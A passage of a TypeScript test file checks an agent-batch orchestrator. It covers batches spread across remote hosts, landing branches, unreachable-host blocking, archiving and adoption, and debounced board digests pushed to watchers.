      { action: 'archive', ids: ['q'], cleanup: false },
      { action: 'stop', ids: ['b', 'f'] },
      { action: 'archive', ids: ['b', 'f'], cleanup: false }
    ])
    expect(w.sessions.get('m')?.archived).toBe(false)
    expect(await b.archive('m', 'all')).toEqual({ attempted: [], succeeded: [], failed: [] })
  })

  it('handleBatch: batch.adopt and batch.archive', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' }), meta('loose')] })
    const b = w.make()
    const adopt = await handleBatch({ id: '1', method: 'batch.adopt', params: { masterId: 'm', sessionIds: ['loose'] } } as never, b, w.registry)
    expect(adopt.handled && (adopt.result as { adopted: string[] }).adopted).toEqual(['loose'])
    const archive = await handleBatch({ id: '2', method: 'batch.archive', params: { masterId: 'm', which: 'done' } } as never, b, w.registry)
    expect(archive.handled && (archive.result as { succeeded: string[] }).succeeded).toEqual(['a'])
    expect(w.batchCalls).toEqual([{ action: 'archive', ids: ['a'], cleanup: false }])
  })
})

// ── the batch across hosts ───────────────────────────────────────────

import type { RemoteChildRecord } from './crossHostAgents'
const MACID = `env_${'m'.repeat(22)}`
const far = (sessionId: string, patch: Partial<RemoteChildRecord> = {}): RemoteChildRecord => ({
  environmentId: MACID,
  sessionId,
  title: `Far ${sessionId}`,
  kind: 'started',
  status: 'running',
  cwd: '/Users/landon/IdeaProjects/repo',
  provider: 'codex',
  model: 'gpt-6.1-sol',
  agentType: 'implementer',
  threadType: 'implementation',
  masterId: 'm',
  seenAt: 5,
  ...patch
})

/** A fake of the batch's reach to other hosts (crossHostAgents.ts): records set by hand, actions logged. */
function fakeRemote(records: RemoteChildRecord[]) {
  const acts: { action: string; ids?: readonly string[]; opts?: { atRest?: boolean } }[] = []
  const adopts: string[][] = []
  let unreachable: string[] = []
  const remote = {
    records,
    acts,
    adopts,
    down: (hosts: string[]) => (unreachable = hosts),
    children: (masterId: string) => records.filter((r) => r.masterId === masterId),
    /** what a host read finds: a test moves a record here, as its host would have */
    onRefresh: null as null | (() => void),
    refresh: async (masterId: string) => {
      remote.onRefresh?.()
      return { children: records.filter((r) => r.masterId === masterId), unreachable }
    },
    act: async (_masterId: string, action: string, ids?: readonly string[], opts?: { atRest?: boolean }) => {
      acts.push({ action, ...(ids ? { ids } : {}), ...(opts ? { opts } : {}) })
      const hit = records.filter((r) => !ids || ids.includes(`${r.environmentId}:${r.sessionId}`))
      if (action === 'archive') for (const r of hit) delete r.masterId
      // An archive on a host out of reach takes the thread out of the batch all the same (crossHostAgents.ts `away`).
      const away = action === 'archive' ? hit.filter((r) => unreachable.includes(r.environmentId)) : []
      return { succeeded: hit.filter((r) => !away.includes(r)).map((r) => `${r.environmentId}:${r.sessionId}`), failed: [], away: away.map((r) => `${r.environmentId}:${r.sessionId}`) }
    },
    adopt: async (_master: SessionMeta, ids: readonly string[]) => {
      adopts.push([...ids])
      return { adopted: ids.filter((id) => id.endsWith(':ok')), refused: ids.filter((id) => !id.endsWith(':ok')).map((id) => ({ sessionId: id, why: 'it is a subagent' })) }
    },
    hostName: (id: string) => (id === MACID ? 'Landon Mac' : null)
  }
  return remote
}

describe('Batches: children on other hosts', () => {
  it('batch.get lists every child with its host and type; a far child running keeps the batch open; idle counts as done there', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', threadType: 'implementation', provider: 'claude', model: 'sonnet' })] })
    const remote = fakeRemote([far('x1')])
    const b = w.make({ environmentId: 'env_box', remote })
    const state = b.get('m')
    expect(state.children).toEqual([
      { sessionId: 'a', environmentId: 'env_box', title: 'T a', status: 'idle', threadType: 'implementation', provider: 'claude', model: 'sonnet' },
      { sessionId: 'x1', environmentId: MACID, title: 'Far x1', status: 'running', threadType: 'implementation', provider: 'codex', model: 'gpt-6.1-sol', seenAt: 5, linkDown: false }
    ])
    expect(state.pending).toEqual(['a', `${MACID}:x1`])
    expect(b.open('m')).toBe(true)
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    remote.records[0].status = 'idle'
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.open('m')).toBe(false)
  })
  it('a far Work build (its record says work) is no lander; a far code build still is', async () => {
    const w = world({ children: [meta('m')] })
    const remote = fakeRemote([far('x1', { status: 'idle', work: true }), far('x2', { status: 'idle' })])
    const b = w.make({ remote })
    b.setRules('m', { steps: [S.land] })
    await b.review('m')
    expect(steps(b.get('m'))).toEqual({ land: ['passed', '0 of 1 landed, 1 left out'] })
  })

  it('a far landing is recorded under <env>:<id>, the land step fetches origin before the gate, and the log names the host', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1')])
    const fetched: string[] = []
    const b = w.make({ remote, fetchFastForward: async (cwd, target) => (fetched.push(`${cwd}@${target}`), { sha: 'feedface00000000', merged: true, pushed: false }) })
    b.landed(w.landed('a'))
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'far-branch', target: 'master', subjects: ['x1: far work'] })).toEqual({ hold: false })
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far-branch', target: 'master', subjects: ['x1: far work'], sha: 'abc' })).toEqual({ hold: false })
    expect(b.get('m').landed).toEqual(['a', `${MACID}:x1`])
    expect(b.get('m').steps[0].log).toContain('far-branch landed on Landon Mac')
    remote.records[0].status = 'done'
    await b.review('m')
    expect(fetched).toEqual(['/repo@master'])
    expect(b.get('m').steps[0].log).toContain('fetched origin: master at feedface00')
    expect(w.runs.map((r) => [r.step, r.notes])).toEqual([
      ['gate', undefined],
      ['release', 'T m; a: did it; x1: far work']
    ])
    expect(b.get('m').steps[0].detail).toBe('2 of 2 landed')
  })
  it('all at once: a far landing is held with its host (pushed to origin there), and the end merges it from origin in landing order', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const fromOrigin: string[] = []
    const b = w.make({ remote, mergeFromOrigin: async (cwd, branch, target, push) => (fromOrigin.push(`${cwd} ${branch}→${target} push=${push}`), { sha: 'beef000000000000', merged: true, pushed: push }), fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.setRules('m', { land: 'all-at-once' })
    expect(b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'ask', branch: 'far-branch', target: 'master', subjects: ['x1: far'], sha: 'beef000000000000000000000000000000000000' })).toEqual({ hold: true })
    expect(b.hold(w.sessions.get('a')!, { cwd: '/wt-a', branch: 'near', target: 'master', push: true, subjects: ['a: near'], head: 'c0ffee0000000000000000000000000000000000' })).toContain('HELD')
    expect(b.get('m').held).toEqual([`${MACID}:x1`, 'a'])
    expect(b.get('m').steps[0].log).toContain('far-branch held for the end (pushed to origin from Landon Mac)')
    await b.review('m')
    expect(fromOrigin).toEqual(['/repo far-branch→master push=true'])
    expect(w.merges).toEqual([{ cwd: '/wt-a', branch: 'near', target: 'master', push: true }])
    expect(b.get('m').landed).toEqual([`${MACID}:x1`, 'a'])
    expect(b.get('m').steps[0].log).toContain('far-branch merged from origin at beef000000')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })
  it('a host out of reach blocks the end naming the host and the child; the master is told once; the host back unblocks', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1')])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    remote.down([MACID])
    await b.review('m')
    expect(b.get('m').blocked).toEqual({ sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID })
    expect(b.get('m').children?.[1].linkDown).toBe(true)
    expect(w.reports).toEqual([{ to: 'm', status: 'blocked', text: expect.stringContaining('"Far x1" (' + MACID + ':x1) on Landon Mac is out of reach') }])
    // A host out of reach wakes the master but is no outcome: it stays read.
    expect(w.marks).toEqual([])
    await b.review('m')
    expect(w.reports).toHaveLength(1)
    expect(w.runs).toHaveLength(0)
    remote.down([])
    remote.records[0].status = 'error'
    await b.review('m')
    expect(b.get('m').blocked).toEqual({ sessionId: `${MACID}:x1`, why: 'errored' })
    expect(w.reports.at(-1)?.text).toContain('on Landon Mac errored')
    expect(w.marks).toEqual(['m'])
    remote.records[0].status = 'done'
    await b.review('m')
    expect(b.get('m').blocked).toBeNull()
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })
  it('a far thread last seen done on a host that no longer answers holds the end: the board names it, the master is told once, and the host back runs the end', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    // The Mac drops off with its thread last seen idle: it may have started again unseen.
    remote.down([MACID])
    await b.review('m')
    expect(w.runs).toHaveLength(0)
    expect(b.get('m').blocked).toEqual({ sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID })
    expect(b.get('m').children?.[1].linkDown).toBe(true)
    expect(b.open('m')).toBe(true)
    expect(w.reports).toEqual([{ to: 'm', status: 'blocked', text: expect.stringContaining(`"Far x1" (${MACID}:x1) on Landon Mac was last seen done, but its host is out of reach`) }])
    expect(w.reports[0].text).toContain("The batch's steps run once the host answers and every thread is done.")
    expect(w.marks).toEqual([])
    // Told once, and nothing runs while the host stays away, however often the watch looks.
    expect(b.checkHosts()).toEqual(['m'])
    await flush()
    await b.review('m')
    expect(w.reports).toHaveLength(1)
    expect(w.runs).toHaveLength(0)
    // The host answers again and its thread is still done: the watch's next look runs the end, with no thread moving.
    remote.down([])
    b.checkHosts()
    await until(() => b.get('m').finishedAt !== null)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.get('m').blocked).toBeNull()
    expect(b.get('m').children?.[1].linkDown).toBe(false)
    // Nothing is out of reach now: the watch has nothing to look at.
    expect(b.checkHosts()).toEqual([])
  })

  it('a far thread that started again while its host was out of reach: the host back shows it working, and the end waits for it', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    remote.down([MACID])
    await b.review('m')
    expect(b.get('m').blocked?.why).toBe('unreachable')
    remote.down([])
    remote.records[0].status = 'running'
    b.checkHosts()
    await until(() => b.get('m').blocked === null)
    await flush()
    expect(w.runs).toHaveLength(0)
    expect(b.open('m')).toBe(true)
    remote.records[0].status = 'idle'
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('the host watch reads a host again while a local thread still works, and the board hears the link is back', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote })
    b.landed(w.landed('a'))
    remote.down([MACID])
    await b.review('m')
    expect(b.get('m').children?.[1].linkDown).toBe(true)
    // A local thread goes back to work: no review would read the far hosts on its own now.
    w.set('a', { status: 'running' })
    remote.down([])
    await b.review('m')
    expect(b.get('m').children?.[1].linkDown).toBe(true)
    const pushed = w.pushes.length
    b.checkHosts()
    await until(() => b.get('m').blocked === null)
    b.flush()
    expect(b.get('m').children?.[1].linkDown).toBe(false)
    expect(w.pushes.length).toBeGreaterThan(pushed)
    expect(w.pushes.at(-1)?.children?.[1].linkDown).toBe(false)
    expect(w.runs).toHaveLength(0)
  })

  it('the far hosts are read one at a time, and the read asked last decides: an older answer that says all is well starts no end past a newer one that finds the host gone', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    // The first read is held open and will say every host answered; the host drops before the second is made.
    let answer = (): void => {}
    const held = new Promise<void>((r) => (answer = r))
    const refresh = remote.refresh
    const out: number[] = []
    let reads = 0
    remote.refresh = async (masterId: string) => {
      const n = ++reads
      out.push(n)
      if (n === 1) {
        await held
        out.splice(out.indexOf(n), 1)
        return { children: remote.children(masterId), unreachable: [] }
      }
      const r = await refresh(masterId)
      out.splice(out.indexOf(n), 1)
      return r
    }
    const first = b.review('m')
    await flush()
    const second = b.review('m')
    const third = b.review('m')
    await flush()
    // The second and third asks share one read, and it waits for the first to come back.
    expect(reads).toBe(1)
    remote.down([MACID])
    answer()
    await Promise.all([first, second, third])
    expect(reads).toBe(2)
    expect(w.runs).toHaveLength(0)
    expect(b.get('m').blocked).toEqual({ sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID })
    expect(w.reports).toHaveLength(1)
    // Back in reach: the next look runs the end, once.
    remote.down([])
    b.checkHosts()
    await until(() => b.get('m').finishedAt !== null)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('a far thread adopted after the end ran, its host out of reach: the review that arms for it reads the host first, and nothing runs', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    // The cycle is over. A far thread joins, last seen idle, and its host drops.
    remote.records.push(far('x1', { status: 'idle' }))
    remote.down([MACID])
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.get('m').blocked).toEqual({ sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID })
    remote.down([])
    b.checkHosts()
    await until(() => w.runs.length === 4)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
  })

  it('a far thread that joins while the hosts are being read was not in that read: the batch is looked at again before any end', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    let answer = (): void => {}
    const held = new Promise<void>((r) => (answer = r))
    const refresh = remote.refresh
    let reads = 0
    remote.refresh = async (masterId: string) => {
      if (++reads === 1) await held
      return refresh(masterId)
    }
    const first = b.review('m')
    await flush()
    // x2 joins, working, while the first read is out.
    remote.records.push(far('x2', { status: 'running' }))
    answer()
    await first
    await flush()
    await flush()
    expect(reads).toBe(2)
    expect(w.runs).toHaveLength(0)
    remote.records[1].status = 'idle'
    await b.review('m')
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('an ask made in the instant a read comes back still decides: the older read starts no end', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    // Between a read's answer and the review that asked for it, a second review asks; by its read the host is gone.
    const inner = b as unknown as { readHosts(id: string): Promise<{ unreachable: string[]; n: number }> }
    const readHosts = inner.readHosts.bind(b)
    let second: Promise<void> | null = null
    inner.readHosts = async (id) => {
      const r = await readHosts(id)
      if (!second) {
        remote.down([MACID])
        second = b.review('m')
      }
      return r
    }
    await b.review('m')
    await second
    expect(w.runs).toHaveLength(0)
    expect(b.get('m').blocked?.why).toBe('unreachable')
  })

  it('the host watch asks for no new read while one is still out: a host slower than the timer is not outrun', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b.landed(w.landed('a'))
    remote.down([MACID])
    await b.review('m')
    expect(b.get('m').blocked?.why).toBe('unreachable')
    // The host is back, and slow: its answer takes longer than the watch's interval.
    remote.down([])
    let answer = (): void => {}
    const held = new Promise<void>((r) => (answer = r))
    const refresh = remote.refresh
    let reads = 0
    remote.refresh = async (masterId: string) => {
      reads++
      await held
      return refresh(masterId)
    }
    expect(b.checkHosts()).toEqual(['m'])
    await flush()
    expect(reads).toBe(1)
    // The timer comes round twice more while that read is out: nothing new is asked.
    expect(b.checkHosts()).toEqual([])
    expect(b.checkHosts()).toEqual([])
    await flush()
    expect(reads).toBe(1)
    answer()
    await until(() => b.get('m').finishedAt !== null)
    expect(reads).toBe(1)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.get('m').blocked).toBeNull()
  })

  it('a far thread that leaves the batch while its host is out of reach no longer holds the end', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote })
    b.landed(w.landed('a'))
    remote.down([MACID])
    await b.review('m')
    expect(b.get('m').blocked?.why).toBe('unreachable')
    // Its record goes (the master archived it, or its host said it is gone).
    delete remote.records[0].masterId
    await b.review('m')
    expect(b.get('m').blocked).toBeNull()
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    expect(b.checkHosts()).toEqual([])
  })

  it('cascade reaches the far children; archive done lists them in succeeded and takes them out of the batch; all archives the running ones too; then archive-children does the same', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'idle' }), far('x2')])
    const b = w.make({ remote })
    await b.cascade('m', 'pause')
    await b.cascade('m', 'resume')
    expect(remote.acts).toEqual([{ action: 'pause' }, { action: 'resume' }])
    const done = await b.archive('m', 'done')
    expect(done.succeeded).toEqual(['a', `${MACID}:x1`])
    expect(remote.acts.at(-1)).toEqual({ action: 'archive', ids: [`${MACID}:x1`] })
    expect(b.get('m').children?.map((c) => c.sessionId)).toEqual(['x2'])
    const all = await b.archive('m', 'all')
    expect(all.succeeded).toEqual([`${MACID}:x2`])
    expect(b.get('m').children).toEqual([])
    // then: archive-children at the end archives the far done ones.
    const w2 = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote2 = fakeRemote([far('y1', { status: 'done' })])
    const b2 = w2.make({ remote: remote2, fetchFastForward: async () => ({ sha: 'x', merged: false, pushed: false }) })
    b2.setRules('m', { then: 'archive-children' })
    b2.landed(w2.landed('a'))
    await b2.review('m')
    expect(remote2.acts).toEqual([{ action: 'archive', ids: [`${MACID}:y1`], opts: { atRest: true } }])
  })
  it('adoptAll sends <env>:<id> ids to their hosts and merges the refusals with the local ones; without the reach they are refused as such', async () => {
    const w = world({ children: [meta('m'), meta('loose')] })
    const remote = fakeRemote([])
    const b = w.make({ remote })
    const r = await b.adoptAll('m', ['loose', `${MACID}:ok`, `${MACID}:sub`, 'nope'])
    expect(r.adopted).toEqual(['loose', `${MACID}:ok`])
    expect(r.refused).toEqual([
      { sessionId: 'nope', why: 'unknown thread' },
      { sessionId: `${MACID}:sub`, why: 'it is a subagent' }
    ])
    expect(remote.adopts).toEqual([[`${MACID}:ok`, `${MACID}:sub`]])
    const plain = world({ children: [meta('m')] }).make()
    expect((await plain.adoptAll('m', [`${MACID}:ok`])).refused).toEqual([{ sessionId: `${MACID}:ok`, why: 'threads on other hosts are not available here' }])
    const answer = await handleBatch({ id: '1', method: 'batch.adopt', params: { masterId: 'm', sessionIds: [`${MACID}:ok`] } } as never, b, w.registry as never)
    expect(answer.handled).toBe(true)
    expect(((answer as { result: { adopted: string[] } }).result).adopted).toEqual([`${MACID}:ok`])
  })
})

describe('the board: batch.board, digests and their watchers', () => {
  afterEach(() => vi.useRealTimers())

  /** A host with a master m and children a (implementation), r (research, waiting), x (errored); n is another master's. */
  function board(opts: { watched?: (masterId: string) => boolean } = {}) {
    const sessions = new Map<string, SessionMeta>(
      [
        meta('a', { masterId: 'm', createdAt: 1, status: 'running' }),
        meta('r', { masterId: 'm', createdAt: 2, status: 'waiting', threadType: 'research' }),
        meta('x', { masterId: 'm', createdAt: 3, status: 'error', failure: { kind: 'rate_limited', account: null, summary: 'Rate limited until 14:00', cause: '429' } }),
        meta('y', { masterId: 'n', createdAt: 4 })
      ].map((s) => [s.id, s])
    )
    const todos = new Map<string, { status: string; name: string }[]>([
      ['a', [{ status: 'completed', name: 'Read the brief' }, { status: 'in_progress', name: 'Write the view' }]]
    ])
    const notes = new Map<string, string>([['r', '## Goal\n\nx\n\n## State\n\n- Three sources read, two to go\n']])
    const row = (sessionId: string, seq: number, event: AgentEvent): EventRow => ({ sessionId, seq, ts: seq, event })
    const tails = new Map<string, EventRow[]>([
      ['a', [row('a', 4, { type: 'assistant-text', text: 'Wrote the view.\nMore below.', delta: false, msgId: 'm1', blockIndex: 0 } as AgentEvent)]],
      [
        'r',
        [
          row('r', 7, { type: 'question-request', requestId: 'q1', questions: [{ question: 'Which market first?', options: [] }] } as unknown as AgentEvent)
        ]
      ]
    ])
    const tailReads: string[] = []
    const eventListeners = new Set<(row: EventRow) => void>()
    const metaListeners = new Set<(m: SessionMeta) => void>()
    const noteListeners = new Set<(id: string, text: string) => void>()
    const children = (masterId: string) =>
      [...sessions.values()].filter((s) => s.masterId === masterId && !s.parentId && !s.archived).sort((p, q) => p.createdAt - q.createdAt)
    const digests = new BoardDigests({
      children,
      meta: (id) => sessions.get(id) ?? null,
      masterOf: (id) => sessions.get(id)?.masterId ?? null,
      todos: (id) => todos.get(id) ?? null,
      notesText: (id) => notes.get(id) ?? null,
      readTail: async (id) => {
        tailReads.push(id)
        return tails.get(id) ?? []
      },
      watched: opts.watched ?? (() => true),
      onEvent: (l) => {
        eventListeners.add(l)
        return () => eventListeners.delete(l)
      },
      onMeta: (l) => {
        metaListeners.add(l)
        return () => metaListeners.delete(l)
      },
      onNotes: (l) => {
        noteListeners.add(l)
        return () => noteListeners.delete(l)
      }
    })
    digests.attach()
    const pushes: BoardPush[] = []
    digests.onPush((p) => pushes.push(p))
    return {
      sessions,
      todos,
      tails,
      digests,
      pushes,
      tailReads,
      append: (r: EventRow) => {
        for (const l of eventListeners) l(r)
      },
      setMeta: (id: string, patch: Partial<SessionMeta>) => {
        const s = { ...sessions.get(id)!, ...patch }
        sessions.set(id, s)
        for (const l of metaListeners) l(s)
      },
      writeNotes: (id: string, text: string) => {
        for (const l of noteListeners) l(id, text)
      },
      row
    }
  }

  const state = (masterId: string) => ({ masterId, steps: [], landed: [], pending: [], held: [], blocked: null, finishedAt: null }) as unknown as BatchState
  /** The board asked once and its children's first tail reads landed (their pushes dropped). */
  const opened = async (h: ReturnType<typeof board>) => {
    await h.digests.board('m', () => state('m'))
    await vi.advanceTimersByTimeAsync(250)
    h.pushes.length = 0
  }

  it("answers the master's children here with a digest each from the host's own folds, and the state", async () => {
    vi.useFakeTimers()
    const h = board()
    await h.digests.board('m', () => state('m'))
    // The tail reads land as pushes (the test below); a later answer has them.
    await vi.advanceTimersByTimeAsync(250)
    const answer = await h.digests.board('m', () => state('m'))
    expect(answer.children.map((c) => c.id)).toEqual(['a', 'r', 'x'])
    expect(answer.state.masterId).toBe('m')
    expect(answer.digests).toEqual({
      a: {
        todos: [
          { content: 'Read the brief', status: 'completed' },
          { content: 'Write the view', status: 'in_progress' }
        ],
        last: 'Wrote the view.'
      },
      r: { state: 'Three sources read, two to go', question: 'Which market first?' },
      x: { failure: 'Rate limited until 14:00', wait: { kind: 'limit' } }
    })
    // Each child's tail was read once; a second board reads nothing.
    expect(h.tailReads.sort()).toEqual(['a', 'r', 'x'])
    await h.digests.board('m', () => state('m'))
    expect(h.tailReads).toHaveLength(3)
  })

  it('handleBatch answers batch.board through the digests, and without them the children and the state alone', async () => {
    const h = board()
    const w = world()
    const b = w.make()
    const withDigests = (await handleBatch({ id: '1', method: 'batch.board', params: { masterId: 'm' } }, b, { batchChildren: () => [...h.sessions.values()].filter((s) => s.masterId === 'm') }, h.digests)) as { result: BatchBoard }
    expect(Object.keys(withDigests.result.digests)).toEqual(['a', 'r', 'x'])
    expect(withDigests.result.state.masterId).toBe('m')
    const bare = (await handleBatch({ id: '2', method: 'batch.board', params: { masterId: 'm' } }, b, w.registry)) as { result: BatchBoard }
    expect(bare.result.children.map((c) => c.id)).toEqual(['a', 'b'])
    expect(bare.result.digests).toEqual({})
    expect(bare.result.state.pending).toEqual(['a', 'b'])
  })

  it("one child's moves inside the window become one push of its new digest; an unchanged digest is never sent", async () => {
    vi.useFakeTimers()
    const h = board()
    await opened(h)
    // Three rows and a meta push for a, inside 250 ms.
    h.todos.set('a', [{ status: 'completed', name: 'Read the brief' }, { status: 'completed', name: 'Write the view' }])
    h.append(h.row('a', 5, { type: 'tool-call', callId: 't2', name: 'TodoWrite', input: {} } as AgentEvent))
    h.append(h.row('a', 6, { type: 'assistant-text', text: 'All done.', delta: false, msgId: 'm2', blockIndex: 0 } as AgentEvent))
    h.append(h.row('a', 7, { type: 'assistant-text', text: 'All', delta: true, msgId: 'm3', blockIndex: 0 } as AgentEvent))
    h.setMeta('a', { activity: 'Running tests' })
    expect(h.pushes).toHaveLength(0)
    vi.advanceTimersByTime(250)
    expect(h.pushes).toEqual([
      {
        masterId: 'm',
        sessionId: 'a',
        digest: {
          todos: [
            { content: 'Read the brief', status: 'completed' },
            { content: 'Write the view', status: 'completed' }
          ],
          last: 'All done.'
        }
      }
    ])
    // A meta push that moves nothing the digest says: nothing goes out.
    h.setMeta('a', { activity: 'Running lint' })
    vi.advanceTimersByTime(250)
    expect(h.pushes).toHaveLength(1)
    // The question answered and the notes' State written: r's digest moves.
    h.append(h.row('r', 8, { type: 'question-resolved', requestId: 'q1' } as unknown as AgentEvent))
    h.writeNotes('r', '## State\n\nFour read\n')
    vi.advanceTimersByTime(250)
    expect(h.pushes.at(-1)).toEqual({ masterId: 'm', sessionId: 'r', digest: { state: 'Four read' } })
  })

  it('answers before a slow tail read resolves, and the digest follows as one push', async () => {
    vi.useFakeTimers()
    const h = board()
    let release!: () => void
    const gate = new Promise<void>((r) => (release = r))
    const slow = new BoardDigests({
      children: (m) => [...h.sessions.values()].filter((s) => s.masterId === m),
      meta: (id) => h.sessions.get(id) ?? null,
      masterOf: (id) => h.sessions.get(id)?.masterId ?? null,
      todos: () => null,
      notesText: () => null,
      readTail: async (id) => {
        await gate
        return h.tails.get(id) ?? []
      },
      watched: () => true
    })
    const got: BoardPush[] = []
    slow.onPush((p) => got.push(p))
    let answered = false
    const answer = slow.board('m', () => state('m')).then((a) => ((answered = true), a))
    await vi.advanceTimersByTimeAsync(0)
    // The read still waits: the answer is in, with what the host held.
    expect(answered).toBe(true)
    expect((await answer).digests).toEqual({ a: {}, r: {}, x: { failure: 'Rate limited until 14:00', wait: { kind: 'limit' } } })
    expect(got).toHaveLength(0)
    release()
    await vi.advanceTimersByTimeAsync(250)
    expect(got).toEqual([
      { masterId: 'm', sessionId: 'a', digest: { last: 'Wrote the view.' } },
      { masterId: 'm', sessionId: 'r', digest: { question: 'Which market first?' } }
    ])
    // Nothing more follows.
    await vi.advanceTimersByTimeAsync(1_000)
    expect(got).toHaveLength(2)
  })

  it("a row that lands while a child's first read is in flight is folded in and pushed once the read is in", async () => {
    vi.useFakeTimers()
    const h = board()
    let release!: () => void
    const gate = new Promise<void>((r) => (release = r))
    const appended = new Set<(r: EventRow) => void>()
    const slow = new BoardDigests({
      children: (m) => [...h.sessions.values()].filter((s) => s.masterId === m),
      meta: (id) => h.sessions.get(id) ?? null,
      masterOf: (id) => h.sessions.get(id)?.masterId ?? null,
      todos: () => null,
      notesText: () => null,
      readTail: async () => {
        await gate
        return []
      },
      watched: () => true,
      onEvent: (l) => {
        appended.add(l)
        return () => appended.delete(l)
      }
    })
    slow.attach()
    const got: BoardPush[] = []
    slow.onPush((p) => got.push(p))
    const answer = slow.board('m', () => state('m'))
    // The row arrives through the registry's listener while the tail read waits.
    for (const l of appended) l(h.row('a', 9, { type: 'assistant-text', text: 'Mid-read.', delta: false, msgId: 'm9', blockIndex: 0 } as AgentEvent))
    expect((await answer).digests.a.last).toBeUndefined()
    release()
    await vi.advanceTimersByTimeAsync(250)
    expect(got.find((p) => p.sessionId === 'a')?.digest.last).toBe('Mid-read.')
  })

  it('a thread that joins with no new row (adopted) has its tail read before its first push', async () => {
    vi.useFakeTimers()
    const h = board()
    await h.digests.board('m', () => state('m'))
    // 'y' was another master's; it joins m's batch through a meta push alone.
    h.tails.set('y', [h.row('y', 3, { type: 'assistant-text', text: 'Earlier words.', delta: false, msgId: 'y1', blockIndex: 0 } as AgentEvent)])
    h.setMeta('y', { masterId: 'm' })
    await vi.advanceTimersByTimeAsync(250)
    expect(h.tailReads).toContain('y')
    expect(h.pushes.find((p) => p.sessionId === 'y')).toEqual({ masterId: 'm', sessionId: 'y', digest: { last: 'Earlier words.' } })
  })

  it('nothing is computed or pushed for a master no socket watches', async () => {
    vi.useFakeTimers()
    let watching = false
    const h = board({ watched: () => watching })
    await opened(h)
    h.append(h.row('a', 5, { type: 'assistant-text', text: 'Unseen.', delta: false, msgId: 'm2', blockIndex: 0 } as AgentEvent))
    vi.advanceTimersByTime(1_000)
    expect(h.pushes).toHaveLength(0)
    // The lines still fold, so a watcher that comes back reads them.
    watching = true
    expect((await h.digests.board('m', () => state('m'))).digests.a.last).toBe('Unseen.')
  })

  it('a digest that moved while nobody watched is pushed again when it moves back', async () => {
    vi.useFakeTimers()
    let watching = true
    const h = board({ watched: () => watching })
    await opened(h)
    const said = (seq: number, text: string) => h.append(h.row('a', seq, { type: 'assistant-text', text, delta: false, msgId: `m${seq}`, blockIndex: 0 } as AgentEvent))
    said(5, 'A')
